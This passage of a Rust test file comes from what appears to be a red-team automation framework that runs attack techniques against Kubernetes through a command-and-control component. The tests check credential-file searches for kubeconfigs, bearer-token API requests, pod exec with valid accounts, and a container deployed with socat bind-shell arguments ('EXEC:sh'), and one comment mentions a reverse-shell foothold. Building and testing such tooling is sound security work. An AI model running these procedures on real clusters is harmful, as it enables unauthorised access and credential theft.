                tool: Some("apt".to_string()),
                ..Procedure::new("ubuntu", "apt-get install -y ${PKG}")
            }],
            cleanup: Some(Procedure {
                tool: Some("apt".to_string()),
                ..Procedure::new("ubuntu", "apt remove -y ${PKG}")
            }),
            ..Ttp::new("install-pkg", "Install Package", "Execution")
        },
        Ttp {
            procedures: vec![Procedure::new("shell", "id")],
            ..Ttp::new("no-cleanup", "No Cleanup TTP", "Discovery")
        },
    ])
}

#[test]
fn build_cleanup_actions_returns_one_action_for_ttp_with_cleanup() {
    use crate::execution_record::ExecutionRecord;
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let pod = Pod::new("victim", "default");
    let pod_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);
    push_exec_edge(&mut campaign, BUILTIN_C2_ID, &pod_id);

    campaign.execution_records.push(ExecutionRecord {
        participant: Some(ran_domain::Participant {
            name: None,
            id: "alice".into(),
            kind: ran_domain::ParticipantKind::Human,
        }),
        id: "cmd-1".to_string(),
        ttp_id: "install-pkg".to_string(),
        ttp_name: "Install Package".to_string(),
        tactic: "Execution".to_string(),
        target_id: pod_id.clone(),
        exec_system_id: BUILTIN_C2_ID.to_string(),
        auth_identity_id: None,
        procedure_id: "ubuntu".to_string(),
        command: "apt-get install -y curl".to_string(),
        execution_environment: None,
        transport_environment: None,
        args: std::collections::HashMap::from([("PKG".to_string(), "curl".to_string())]),
        success: true,
        partial: false,
        exit_code: 0,
        results: vec![],
        fail_reason: String::new(),
        started_at_ms: 0,
        completed_at_ms: 1,
        is_cleanup: false,
        reasoning: String::new(),
        discovered_entities: vec![],
        discovered_relations: vec![],
    });
    campaign.execution_records.push(ExecutionRecord {
        participant: None,
        id: "cmd-2".to_string(),
        ttp_id: "no-cleanup".to_string(),
        ttp_name: "No Cleanup TTP".to_string(),
        execution_environment: None,
        transport_environment: None,
        tactic: "Discovery".to_string(),
        target_id: pod_id.clone(),
        exec_system_id: BUILTIN_C2_ID.to_string(),
        auth_identity_id: None,
        procedure_id: "shell".to_string(),
        command: "id".to_string(),
        args: std::collections::HashMap::new(),
        success: true,
        partial: false,
        exit_code: 0,
        results: vec![],
        fail_reason: String::new(),
        started_at_ms: 2,
        completed_at_ms: 3,
        is_cleanup: false,
        reasoning: String::new(),
        discovered_entities: vec![],
        discovered_relations: vec![],
    });

    let armory = cleanup_armory();
    let actions = campaign.build_cleanup_actions(&armory);

    assert_eq!(
        actions.len(),
        1,
        "only the TTP with a cleanup procedure should produce an action"
    );
    assert!(
        actions[0].is_cleanup,
        "cleanup action must have is_cleanup=true"
    );
    assert_eq!(
        actions[0].participant,
        campaign.execution_records[0].participant
    );
    assert_eq!(actions[0].ttp.id, "install-pkg_cleanup");
    assert_eq!(actions[0].target_id, pod_id);

    let mut legacy = serde_json::to_value(&campaign.execution_records[0]).unwrap();
    legacy.as_object_mut().unwrap().remove("participant");
    let legacy: ExecutionRecord = serde_json::from_value(legacy).unwrap();
    assert_eq!(legacy.participant, None);
    campaign.execution_records[0] = legacy;
    assert_eq!(campaign.build_cleanup_actions(&armory)[0].participant, None);
}

#[test]
fn build_cleanup_actions_preserves_original_args_in_cleanup_command() {
    use crate::execution_record::ExecutionRecord;
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let pod = Pod::new("victim", "default");
    let pod_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);
    push_exec_edge(&mut campaign, BUILTIN_C2_ID, &pod_id);

    campaign.execution_records.push(ExecutionRecord {
        participant: None,
        id: "cmd-1".to_string(),
        ttp_id: "install-pkg".to_string(),
        ttp_name: "Install Package".to_string(),
        tactic: "Execution".to_string(),
        target_id: pod_id.clone(),
        exec_system_id: BUILTIN_C2_ID.to_string(),
        auth_identity_id: None,
        procedure_id: "ubuntu".to_string(),
        command: "apt-get install -y wget".to_string(),
        execution_environment: None,
        transport_environment: None,
        args: std::collections::HashMap::from([("PKG".to_string(), "wget".to_string())]),
        success: true,
        partial: false,
        exit_code: 0,
        results: vec![],
        fail_reason: String::new(),
        started_at_ms: 0,
        completed_at_ms: 1,
        is_cleanup: false,
        reasoning: String::new(),
        discovered_entities: vec![],
        discovered_relations: vec![],
    });

    let armory = cleanup_armory();
    let actions = campaign.build_cleanup_actions(&armory);

    assert_eq!(actions.len(), 1);
    assert!(
        actions[0].procedure.command.contains("wget"),
        "cleanup command should use original PKG=wget arg, got: {}",
        actions[0].procedure.command
    );
}

#[test]
fn build_cleanup_actions_preserves_kubernetes_auth_identity() {
    use crate::execution_record::ExecutionRecord;

    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let target_id = campaign
        .entities
        .values::<K8sCluster>()
        .next()
        .expect("cluster")
        .entity_id()
        .0;
    let mut credential = K8sCredential::new("https://cluster.example").with_name("operator");
    credential.active = true;
    let credential_id = credential.entity_id().0;
    campaign.entities.insert_typed(credential);
    let armory = Armory::from_ttps(vec![Ttp {
        procedures: vec![Procedure::new(
            "kubectl",
            "kubectl ${K8S_AUTH} create namespace demo",
        )],
        cleanup: Some(Procedure::new(
            "kubectl",
            "kubectl ${K8S_AUTH} delete namespace demo",
        )),
        ..Ttp::new("create-demo", "Create Demo", "Persistence")
    }]);
    campaign.execution_records.push(ExecutionRecord {
        participant: None,
        id: "cmd-1".to_string(),
        ttp_id: "create-demo".to_string(),
        ttp_name: "Create Demo".to_string(),
        tactic: "Persistence".to_string(),
        target_id,
        exec_system_id: BUILTIN_C2_ID.to_string(),
        execution_environment: None,
        transport_environment: None,
        auth_identity_id: Some(credential_id.clone()),
        procedure_id: "kubectl".to_string(),
        command: "kubectl --kubeconfig \"$KUBECONFIG\" create namespace demo".to_string(),
        args: HashMap::new(),
        success: true,
        partial: false,
        exit_code: 0,
        results: vec![],
        fail_reason: String::new(),
        started_at_ms: 0,
        completed_at_ms: 1,
        is_cleanup: false,
        reasoning: String::new(),
        discovered_entities: vec![],
        discovered_relations: vec![],
    });

    let actions = campaign.build_cleanup_actions(&armory);

    assert_eq!(actions.len(), 1);
    assert_eq!(
        actions[0].auth_identity_id.as_deref(),
        Some(credential_id.as_str())
    );
    assert_eq!(
        actions[0].procedure.command,
        "kubectl --kubeconfig \"$KUBECONFIG\" delete namespace demo"
    );
}

// ---------------------------------------------------------------------------
// materialize_k8s_request tests
// ---------------------------------------------------------------------------

use super::execution::{ground_json_value, materialize_k8s_request};

#[test]
fn active_kubeconfig_keeps_structured_request_for_native_execution() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let target_id = campaign
        .entities
        .values::<K8sCluster>()
        .next()
        .expect("cluster")
        .entity_id()
        .0;
    let mut credential = K8sCredential::new("https://cluster.example").with_name("operator");
    credential.active = true;
    let credential_id = credential.entity_id().0;
    campaign.entities.insert_typed(credential);
    let ttp = Ttp {
        status: "enabled".to_string(),
        procedures: vec![Procedure {
            k8s_request: Some(serde_json::json!({
                "authentication": "${K8S_AUTH}",
                "api_server": "https://cluster.example",
                "api": "/api/v1",
                "resource": "namespaces",
                "cluster_scoped": true
            })),
            ..Procedure::new("k8s-request", "")
        }],
        ..Ttp::new("get-namespaces", "Get Namespaces", "Discovery")
    };
    let armory = Armory::from_ttps(vec![ttp]);

    let exec = campaign
        .prepare_action(
            ExecuteActionRequest {
                participant: None,
                action_id: "get-namespaces".to_string(),
                exec_system_id: None,
                auth_identity_id: Some(credential_id.clone()),
                target_id,
                procedure_id: Some("k8s-request".to_string()),
                args: HashMap::new(),
                execution_timeout_seconds: None,
                reasoning: None,
            },
            &armory,
        )
        .expect("active kubeconfig should prepare native request");

    assert_eq!(
        exec.auth_identity_id.as_deref(),
        Some(credential_id.as_str())
    );
    assert_eq!(
        exec.procedure
            .k8s_request
            .as_ref()
            .and_then(|request| request.get("authentication"))
            .and_then(serde_json::Value::as_str),
        Some("--kubeconfig \"$KUBECONFIG\"")
    );
    assert_eq!(exec.procedure.command, "GET /api/v1/namespaces");
    assert!(exec.exec_chain.is_empty());
    assert_eq!(exec.exec_system_id, BUILTIN_C2_ID);
}

#[test]
fn active_kubeconfig_request_uses_namespace_target_and_records_request_line() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let namespace = Namespace::new("dungeon");
    let target_id = namespace.entity_id().0;
    campaign.entities.insert_typed(namespace);
    let mut credential = K8sCredential::new("https://cluster.example").with_name("operator");
    credential.active = true;
    let credential_id = credential.entity_id().0;
    campaign.entities.insert_typed(credential);
    let ttp = Ttp {
        status: "enabled".to_string(),
        params: vec![
            TtpParam {
                name: "NS".to_string(),
                param_type: "Namespace".to_string(),
                description: String::new(),
                required: true,
                default: "${NS}".to_string(),
                options: vec![],
            },
            TtpParam {
                name: "ALL_NS".to_string(),
                param_type: "bool".to_string(),
                description: String::new(),
                required: true,
                default: "false".to_string(),
                options: vec![],
            },
        ],
        procedures: vec![Procedure {
            k8s_request: Some(serde_json::json!({
                "authentication": "${K8S_AUTH}",
                "api_server": "https://cluster.example",
                "api": "/api/v1",
                "resource": "pods",
                "namespace": "${NS}",
                "cluster_scoped": "${ALL_NS}",
                "query": "limit=500"
            })),
            ..Procedure::new("k8s-request", "")
        }],
        ..Ttp::new("get-pods", "Get Pods", "Discovery")
    };
    let armory = Armory::from_ttps(vec![ttp]);

    let exec = campaign
        .prepare_action(
            ExecuteActionRequest {
                participant: None,
                action_id: "get-pods".to_string(),
                exec_system_id: None,
                auth_identity_id: Some(credential_id),
                target_id,
                procedure_id: Some("k8s-request".to_string()),
                args: HashMap::new(),
                execution_timeout_seconds: None,
                reasoning: None,
            },
            &armory,
        )
        .expect("namespaced native request should prepare");

    assert_eq!(exec.args.get("NS").map(String::as_str), Some("dungeon"));
    assert_eq!(
        exec.procedure.command,
        "GET /api/v1/namespaces/dungeon/pods?limit=500"
    );
    let request = exec.procedure.k8s_request.expect("structured request");
    assert_eq!(request["namespace"], "dungeon");
    assert_eq!(request["cluster_scoped"], "false");
}

fn repository_armory() -> Armory {
    let path = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../armory/TTPs");
    Armory::load_from_dir(path).expect("repository armory should load")
}

#[test]
fn pod_and_node_kubeconfig_searches_are_bounded_and_configurable() {
    let armory = repository_armory();
    let cases = [
        (
            "search-pod-kubeconfig-files",
            "System",
            "/",
            r#"["root/.kube","etc/kubernetes"]"#,
            r#"["proc","sys","dev"]"#,
        ),
        (
            "search-node-kubeconfig-files",
            "Node",
            "${SRC.MOUNT_PATH}",
            r#"["etc/kubernetes","var/lib/kubelet","root/.kube","etc/rancher","etc/k0s","var/lib/k0s/pki","var/snap/microk8s/current/credentials"]"#,
            r#"["proc","sys","dev","var/lib/kubelet/pods","var/lib/kubelet/plugins","var/lib/kubelet/plugins_registry","var/lib/kubelet/device-plugins"]"#,
        ),
    ];

    for (action_id, target_kind, mount_default, path_defaults, exclusion_defaults) in cases {
        let ttp = armory.get_ttp(action_id).expect("kubeconfig search TTP");
        assert_eq!(
            ttp.requires.get("kind").and_then(serde_json::Value::as_str),
            Some(target_kind)
        );
        assert_eq!(
            ttp.requires
                .get("filesystemAccess")
                .and_then(serde_json::Value::as_bool),
            (action_id == "search-node-kubeconfig-files").then_some(true)
        );

        let mount_path = ttp
            .params
            .iter()
            .find(|param| param.name == "MOUNT_PATH")
            .expect("optional search root parameter");
        let search_paths = ttp
            .params
            .iter()
            .find(|param| param.name == "SEARCH_PATHS")
            .expect("configurable Kubernetes search paths");
        let excluded_dirs = ttp
            .params
            .iter()
            .find(|param| param.name == "EXCLUDED_DIRS")
            .expect("configurable directory exclusion parameter");
        assert!(!mount_path.required);
        assert_eq!(mount_path.default, mount_default);
        assert_eq!(search_paths.param_type, "stringList");
        assert_eq!(search_paths.default, path_defaults);
        assert_eq!(excluded_dirs.param_type, "stringList");
        assert_eq!(excluded_dirs.default, exclusion_defaults);

        let args: HashMap<_, _> = ttp
            .params
            .iter()
            .map(|param| (param.name.clone(), param.default.clone()))
            .collect();
        let command = crate::grounding::resolve_template(&ttp.procedures[0].command, &args);
        assert!(!command.contains("find \"$root\""));
        assert!(command.contains("runner=\"\""));
        assert!(command.contains("runner=\"timeout -k 1s 6s\""));
        assert!(command.contains("runner=\"busybox timeout -k 1s 6s\""));
        assert!(command.contains(
            "else echo \"kubeconfig search skipped: timeout is unavailable\" >&2; exit 0;"
        ));
        assert!(command.contains("$runner find \"$search_root\" -maxdepth 4"));
        assert!(!command.contains("--exclude-dir"));
        for pattern in [
            "-name config",
            "-name '*.conf'",
            "-name '*.config'",
            "-name '*kubeconfig*'",
            "-name '*.yaml'",
            "-name '*.yml'",
        ] {
            assert!(
                command.contains(pattern),
                "{action_id} should filter candidate files by {pattern}: {command}"
            );
        }
        assert!(command.ends_with("-exec grep -swIl -e '${PATTERN}' {} \\; || true; done"));
        let syntax = std::process::Command::new("sh")
            .args(["-n", "-c", &command])
            .status()
            .expect("POSIX shell should be available to validate procedure syntax");
        assert!(syntax.success(), "invalid shell syntax for {action_id}");
    }

    let pod_ttp = armory
        .get_ttp("search-pod-kubeconfig-files")
        .expect("pod kubeconfig search TTP");
    let mut args: HashMap<_, _> = pod_ttp
        .params
        .iter()
        .map(|param| (param.name.clone(), param.default.clone()))
        .collect();
    args.insert("MOUNT_PATH".to_string(), String::new());
    let command = crate::grounding::resolve_template(&pod_ttp.procedures[0].command, &args);
    assert!(
        command.starts_with("root=''; [ -n \"$root\" ] || root=/;"),
        "an empty search root must fall back to the local filesystem root: {command}"
    );

    args.insert(
        "SEARCH_PATHS".to_string(),
        r#"["custom/kubernetes"]"#.to_string(),
    );
    args.insert(
        "EXCLUDED_DIRS".to_string(),
        r#"["tmp","cache"]"#.to_string(),
    );
    let command = crate::grounding::resolve_template(&pod_ttp.procedures[0].command, &args);
    assert!(command.contains("\"$prefix\"/custom/kubernetes"));
    assert!(!command.contains("\"$prefix\"/etc/kubernetes"));
    assert!(command.contains("-type d -path \"$prefix/tmp\" -prune -o"));
    assert!(command.contains("-type d -path \"$prefix/cache\" -prune -o"));
    assert!(!command.contains("$prefix/proc"));
}

#[test]
fn deploy_container_uses_selected_identity_namespace_for_cluster_target() {
    let cluster = K8sCluster::new("kubernetes").with_server(Some("https://127.0.0.1:6443".into()));
    let cluster_id = cluster.entity_id().0;
    let mut campaign = Campaign::bootstrap("Ran", cluster);
    let mut credential =
        K8sCredential::new("https://127.0.0.1:6443").with_name("kubernetes-admin@kubernetes");
    credential.active = true;
    credential.default_namespace = Some("operators".to_string());
    credential
        .entitlements
        .push(RbacPermission::new("create", "pods"));
    let credential_id = credential.entity_id().0;
    campaign.entities.insert_typed(credential);
    push_relation(
        &mut campaign,
        &AuthenticatesTo::new(&credential_id, &cluster_id),
    );

    let exec = campaign
        .prepare_action(
            ExecuteActionRequest {
                participant: None,
                action_id: "deploy-container".to_string(),
                target_id: cluster_id,
                exec_system_id: None,
                auth_identity_id: Some(credential_id),
                procedure_id: Some("kubectl".to_string()),
                args: HashMap::from([
                    ("PodName".to_string(), "debug".to_string()),
                    ("Namespace".to_string(), String::new()),
                    (
                        "Arguments".to_string(),
                        "[\"TCP-LISTEN:8080,fork,reuseaddr\",\"EXEC:sh\"]".to_string(),
                    ),
                ]),
                execution_timeout_seconds: None,
                reasoning: None,
            },
            &repository_armory(),
        )
        .expect("deploy-container should prepare");

    assert_eq!(
        exec.args.get("Namespace").map(String::as_str),
        Some("operators")
    );
    assert!(exec
        .procedure
        .command
        .contains(r#""namespace": "operators""#));
}

fn valid_accounts_campaign() -> (Campaign, String, String) {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let pod = Pod::new("target", "default");
    let pod_id = pod.entity_id().0;
    campaign.entities.insert_typed(pod);
    let mut credential = K8sCredential::new("https://cluster.example").with_name("operator");
    credential.active = true;
    credential
        .entitlements
        .push(RbacPermission::new("create", "pods/exec"));
    let credential_id = credential.entity_id().0;
    campaign.entities.insert_typed(credential);
    (campaign, pod_id, credential_id)
}

#[test]
fn valid_accounts_one_shot_targets_selected_pod_authoritatively() {
    let (mut campaign, pod_id, credential_id) = valid_accounts_campaign();
    let armory = repository_armory();
    let exec = campaign
        .prepare_action(
            ExecuteActionRequest {
                participant: None,
                action_id: armory::VALID_ACCOUNTS_KUBECONFIG_ID.to_string(),
                target_id: pod_id.clone(),
                exec_system_id: None,
                auth_identity_id: None,
                procedure_id: Some("kubectl".to_string()),
                args: HashMap::from([
                    ("Interactive".to_string(), "false".to_string()),
                    ("Container".to_string(), "debug".to_string()),
                    ("NAMESPACE".to_string(), "other".to_string()),
                    ("PODNAME".to_string(), "wrong".to_string()),
                ]),
                execution_timeout_seconds: None,
                reasoning: None,
            },
            &armory,
        )
        .expect("Valid Accounts one-shot should prepare");

    assert_eq!(exec.target_id, pod_id);
    assert_eq!(
        exec.auth_identity_id.as_deref(),
        Some(credential_id.as_str())
    );
    assert_eq!(exec.exec_system_id, BUILTIN_C2_ID);
    assert_eq!(
        exec.procedure.command,
        "kubectl --kubeconfig \"$KUBECONFIG\" exec -n default target -c debug -- true"
    );
    assert_eq!(
        exec.args.get("NAMESPACE").map(String::as_str),
        Some("default")
    );
    assert_eq!(exec.args.get("PODNAME").map(String::as_str), Some("target"));
    assert_eq!(
        exec.ttp.effects,
        ["k8s.can-exec(c2/Ran, ns/default/pod/target)"]
    );
}

#[test]
fn valid_accounts_interactive_defaults_to_first_discovered_container() {
    let (mut campaign, pod_id, _) = valid_accounts_campaign();
    let pod = campaign
        .entities
        .find_mut::<Pod>(&EntityId::new(&pod_id))
        .expect("target pod");
    pod.containers = vec![
        Container {
            name: "redis".to_string(),
            image: "redis:7".to_string(),
            args: vec![],
            ports: vec![],
            volume_mounts: vec![],
        },
        Container {
            name: "metrics".to_string(),
            image: "exporter:latest".to_string(),
            args: vec![],
            ports: vec![],
            volume_mounts: vec![],
        },
    ];

    let exec = campaign
        .prepare_action(
            ExecuteActionRequest {
                participant: None,
                action_id: armory::VALID_ACCOUNTS_KUBECONFIG_ID.to_string(),
                target_id: pod_id,
                exec_system_id: None,
                auth_identity_id: None,
                procedure_id: Some("kubectl".to_string()),
                args: HashMap::new(),
                execution_timeout_seconds: None,
                reasoning: None,
            },
            &repository_armory(),
        )
        .expect("interactive Valid Accounts action should prepare");

    assert_eq!(exec.procedure.command, "c2.kubectl_exec(redis)");
    assert!(matches!(
        exec.operation,
        ExecutionOperation::KubernetesExecSession { ref container }
            if container.as_deref() == Some("redis")
    ));
    assert_eq!(
        exec.args.get("Container").map(String::as_str),
        Some("redis")
    );
}

#[test]
fn valid_accounts_rejects_former_cluster_target_shape() {
    let (mut campaign, _, credential_id) = valid_accounts_campaign();
    let cluster_id = campaign
        .entities
        .values::<K8sCluster>()
        .next()
        .expect("cluster")
        .entity_id()
        .0;
    let error = campaign
        .prepare_action(
            ExecuteActionRequest {
                participant: None,
                action_id: armory::VALID_ACCOUNTS_KUBECONFIG_ID.to_string(),
                target_id: cluster_id,
                exec_system_id: None,
                auth_identity_id: Some(credential_id),
                procedure_id: None,
                args: HashMap::from([
                    ("Namespace".to_string(), "default".to_string()),
                    ("PodName".to_string(), "target".to_string()),
                ]),
                execution_timeout_seconds: None,
                reasoning: None,
            },
            &repository_armory(),
        )
        .expect_err("Cluster-target compatibility must be removed");

    match error {
        ExecuteActionError::InvalidInput(message) => {
            assert!(message.contains("requires a Pod target"));
        }
        other => panic!("expected invalid input, got {other:?}"),
    }
}

#[test]
fn valid_accounts_grants_exec_edge_only_after_success() {
    fn prepare(campaign: &mut Campaign, target_id: &str) -> ExecTtp {
        campaign
            .prepare_action(
                ExecuteActionRequest {
                    participant: None,
                    action_id: armory::VALID_ACCOUNTS_KUBECONFIG_ID.to_string(),
                    target_id: target_id.to_string(),
                    exec_system_id: None,
                    auth_identity_id: None,
                    procedure_id: None,
                    args: HashMap::from([("Interactive".to_string(), "false".to_string())]),
                    execution_timeout_seconds: None,
                    reasoning: None,
                },
                &repository_armory(),
            )
            .expect("Valid Accounts action should prepare")
    }

    let (mut failed_campaign, failed_pod_id, _) = valid_accounts_campaign();
    let failed_exec = prepare(&mut failed_campaign, &failed_pod_id);
    let failed_event = TtpExecuted {
        id: failed_exec.id.clone(),
        success: false,
        results: vec!["forbidden".to_string()],
        exit_code: 1,
        fail_reason: "forbidden".to_string(),
        session_connected: None,
    };
    failed_campaign
        .on_ttp_executed(&failed_exec, &failed_event)
        .expect("failed execution should be recorded");
    assert!(!failed_campaign.reachable_pods().contains(&failed_pod_id));

    let (mut successful_campaign, successful_pod_id, _) = valid_accounts_campaign();
    let successful_exec = prepare(&mut successful_campaign, &successful_pod_id);
    let successful_event = TtpExecuted {
        id: successful_exec.id.clone(),
        success: true,
        results: vec!["ok".to_string()],
        exit_code: 0,
        fail_reason: String::new(),
        session_connected: None,
    };
    successful_campaign
        .on_ttp_executed(&successful_exec, &successful_event)
        .expect("successful execution should apply effects");
    assert!(successful_campaign
        .reachable_pods()
        .contains(&successful_pod_id));
}

/// Minimal armory with a curl tool TTP for use in k8s_request and http_request tests.
fn curl_armory() -> Armory {
    Armory::from_ttps(vec![Ttp {
        status: "disabled".to_string(),
        procedures: vec![Procedure {
            tool: Some("curl".to_string()),
            ..Procedure::new(
                "curl",
                concat!(
                    "curl -sS --fail",
                    " {% if FOLLOW_REDIRECTS %}-L {% endif %}",
                    " -m ${TIMEOUT} -X ${METHOD}",
                    " {% if USE_CA %}{% if CA_PATH %}--cacert '${CA_PATH}' {% endif %}",
                    " {% else %}--insecure {% endif %}",
                    " {% for name, value in HEADERS %}-H \"{{ name }}: {{ value }}\" {% endfor %}",
                    " {% if PAYLOAD %}--data '${PAYLOAD}' {% endif %}",
                    " {% if OUTPUT %}-o '${OUTPUT}' {% endif %}",
                    " '${URL}'"
                ),
            )
        }],
        tool_slot: Some("http-request".to_string()),
        ..Ttp::new("curl", "curl", "Execution")
    }])
}

#[test]
fn materialize_k8s_request_namespaced_url() {
    let mut procedure = Procedure {
        k8s_request: Some(serde_json::json!({
            "authentication": "${K8S_AUTH}",
            "api_server": "https://10.0.0.1:6443",
            "api": "/api/v1",
            "resource": "pods",
            "namespace": "default",
            "cluster_scoped": "false",
            "query": "limit=500",
            "use_ca": false
        })),
        ..Procedure::new("k8s-request", "")
    };
    materialize_k8s_request(&mut procedure, &curl_armory(), Some("mytoken")).unwrap();
    assert!(
        procedure
            .command
            .contains("10.0.0.1:6443/api/v1/namespaces/default/pods?limit=500"),
        "command was: {}",
        procedure.command
    );
    assert!(procedure.command.contains("Bearer mytoken"));
    assert!(
        procedure.k8s_request.is_none(),
        "k8s_request should be consumed"
    );
}

#[test]
fn materialize_k8s_request_uses_curl_for_armory_selector_key() {
    let mut procedure = Procedure {
        tool: Some("k8s-request".to_string()),
        k8s_request: Some(serde_json::json!({
            "authentication": "${K8S_AUTH}",
            "api_server": "https://10.0.0.1:6443",
            "api": "/api/v1",
            "resource": "pods",
            "use_ca": false
        })),
        ..Procedure::new("k8s-request", "")
    };

    materialize_k8s_request(&mut procedure, &curl_armory(), Some("mytoken")).unwrap();
    assert!(procedure.command.starts_with("curl "));
    assert!(procedure.command.contains("Bearer mytoken"));
}

#[test]
fn materialize_k8s_request_cluster_scoped_when_flag_true() {
    let mut procedure = Procedure {
        k8s_request: Some(serde_json::json!({
            "authentication": "${K8S_AUTH}",
            "api_server": "https://10.0.0.1:6443",
            "api": "/api/v1",
            "resource": "pods",
            "namespace": "default",
            "cluster_scoped": "true",
            "query": "limit=500",
            "use_ca": false
        })),
        ..Procedure::new("k8s-request", "")
    };
    materialize_k8s_request(&mut procedure, &curl_armory(), Some("tok")).unwrap();
    assert!(
        procedure
            .command
            .contains("10.0.0.1:6443/api/v1/pods?limit=500"),
        "command was: {}",
        procedure.command
    );
    assert!(
        !procedure.command.contains("namespaces"),
        "cluster-scoped URL must not contain 'namespaces', got: {}",
        procedure.command
    );
}

#[test]
fn materialize_k8s_request_cluster_scoped_when_namespace_empty() {
    let mut procedure = Procedure {
        k8s_request: Some(serde_json::json!({
            "authentication": "${K8S_AUTH}",
            "api_server": "https://10.0.0.1:6443",
            "api": "/apis/rbac.authorization.k8s.io/v1",
            "resource": "clusterroles",
            "use_ca": false
        })),
        ..Procedure::new("k8s-request", "")
    };
    materialize_k8s_request(&mut procedure, &curl_armory(), Some("tok")).unwrap();
    assert!(
        procedure
            .command
            .contains("10.0.0.1:6443/apis/rbac.authorization.k8s.io/v1/clusterroles"),
        "command was: {}",
        procedure.command
    );
    assert!(!procedure.command.contains("namespaces"));
}

#[test]
fn materialize_k8s_request_no_token_no_auth_header() {
    let mut procedure = Procedure {
        k8s_request: Some(serde_json::json!({
            "authentication": "${K8S_AUTH}",
            "api_server": "https://10.0.0.1:6443",
            "api": "/api/v1",
            "resource": "nodes",
            "use_ca": false
        })),
        ..Procedure::new("k8s-request", "")
    };
    materialize_k8s_request(&mut procedure, &curl_armory(), None).unwrap();
    assert!(
        !procedure.command.contains("Authorization"),
        "empty token must not produce Authorization header, got: {}",
        procedure.command
    );
}

#[test]
fn materialize_k8s_request_noop_when_field_absent() {
    let mut procedure = Procedure::new("kubectl", "kubectl get pods");
    materialize_k8s_request(&mut procedure, &curl_armory(), None).unwrap();
    assert_eq!(procedure.command, "kubectl get pods");
}

#[test]
fn materialize_k8s_request_namespaced_when_cluster_scoped_omitted() {
    let mut procedure = Procedure {
        k8s_request: Some(serde_json::json!({
            "authentication": "${K8S_AUTH}",
            "api_server": "https://10.0.0.1:6443",
            "api": "/api/v1",
            "resource": "pods",
            "namespace": "kube-system",
            "use_ca": false
        })),
        ..Procedure::new("k8s-request", "")
    };
    materialize_k8s_request(&mut procedure, &curl_armory(), None).unwrap();
    assert!(
        procedure.command.contains("namespaces/kube-system/pods"),
        "omitting cluster_scoped must default to namespaced; got: {}",
        procedure.command
    );
}

/// The env-var service lifecycle, driven all the way into the knowledge graph:
/// a foothold with no cluster and no namespace, then the same Service learned
/// for real.
#[test]
fn an_env_derived_service_lives_under_the_cluster_until_its_namespace_is_known() {
    use ran_domain::{K8sService, UnknownSystem};

    let mut campaign =
        Campaign::bootstrap_with_knowledge("ran", crate::InitialKnowledge::default());

    let mut system = UnknownSystem::new("10.244.0.9");
    for (k, v) in [
        ("KUBERNETES_SERVICE_HOST", "10.96.0.1"),
        ("KUBERNETES_SERVICE_PORT", "443"),
        ("NETSHOOT_CONSOLE_SERVICE_HOST", "10.103.114.223"),
        ("NETSHOOT_CONSOLE_SERVICE_PORT", "80"),
    ] {
        system.system.env_vars.insert(k.to_string(), v.to_string());
    }
    campaign.entities.insert_typed(system);

    let rules = crate::analyzers::default_rules();
    let facts = crate::rules::run_rules_fixpoint(&campaign, &rules, crate::FactsUpdate::default());
    campaign.apply_facts(&facts);

    let cluster_id = EntityId::new("k8s/cluster/cluster-10-96-0-1");
    let parked = EntityId::new("ns/?/svc/netshoot-console");

    // The parked service has no namespace to hold it, so the cluster does.
    assert!(
        campaign
            .graph
            .targets_of(&cluster_id, "contains")
            .contains(&&parked),
        "parked service should be contained by the derived cluster, graph has {:?}",
        campaign.graph.targets_of(&cluster_id, "contains")
    );

    // The Kubernetes API now reveals the same ClusterIP in namespace `demo`.
    let mut real = K8sService::new("netshoot-console", "demo");
    real.cluster_ip = Some("10.103.114.223".to_string());
    let real_id = real.entity_id();
    let mut update = crate::FactsUpdate::default();
    update.new_entities.push(Box::new(real));
    let facts = crate::rules::run_rules_fixpoint(&campaign, &rules, update);
    campaign.apply_facts(&facts);

    // The placeholder is gone, and the service now hangs off its namespace
    // only - not off the cluster as well.
    assert!(campaign.entities.find::<K8sService>(&parked).is_none());
    assert!(campaign
        .graph
        .targets_of(&EntityId::new("ns/demo"), "contains")
        .contains(&&real_id));
    assert!(
        !campaign
            .graph
            .targets_of(&cluster_id, "contains")
            .contains(&&real_id),
        "a placed service must not also hang off the cluster"
    );
    // ...and the namespace it landed in is itself inside the cluster.
    assert!(campaign
        .graph
        .targets_of(&cluster_id, "contains")
        .contains(&&EntityId::new("ns/demo")));
}

/// The workshop shape: a socat reverse shell into a container, nothing else
/// known. Reading its environment must produce a legible picture - a cluster,
/// the pod we are standing in, and the service it can reach.
#[test]
fn reading_env_vars_from_a_foothold_draws_the_cluster_the_pod_and_its_service() {
    use ran_domain::UnknownSystem;

    let raw = "KUBERNETES_SERVICE_PORT=443
KUBERNETES_PORT=tcp://10.96.0.1:443
NETSHOOT_CONSOLE_PORT_80_TCP_ADDR=10.103.114.223
HOSTNAME=netshoot
PORT=8080
NETSHOOT_CONSOLE_PORT_80_TCP_PORT=80
HOME=/root
NETSHOOT_CONSOLE_PORT_80_TCP_PROTO=tcp
SOCAT_VERSION=1.8.1.3
NETSHOOT_CONSOLE_PORT_80_TCP=tcp://10.103.114.223:80
KUBERNETES_PORT_443_TCP_ADDR=10.96.0.1
NETSHOOT_CONSOLE_SERVICE_PORT_HTTP=80
KUBERNETES_PORT_443_TCP_PORT=443
KUBERNETES_PORT_443_TCP_PROTO=tcp
NETSHOOT_CONSOLE_SERVICE_HOST=10.103.114.223
KUBERNETES_PORT_443_TCP=tcp://10.96.0.1:443
KUBERNETES_SERVICE_PORT_HTTPS=443
KUBERNETES_SERVICE_HOST=10.96.0.1
SOCAT_PID=2897
NETSHOOT_CONSOLE_SERVICE_PORT=80
NETSHOOT_CONSOLE_PORT=tcp://10.103.114.223:80";

    let mut campaign =
        Campaign::bootstrap_with_knowledge("ran", crate::InitialKnowledge::default());
    let mut system = UnknownSystem::new("10.244.0.9");
    for (k, v) in raw.lines().filter_map(|l| l.split_once('=')) {
        system.system.env_vars.insert(k.to_string(), v.to_string());
    }
    let system_id = system.entity_id();
    campaign.entities.insert_typed(system);

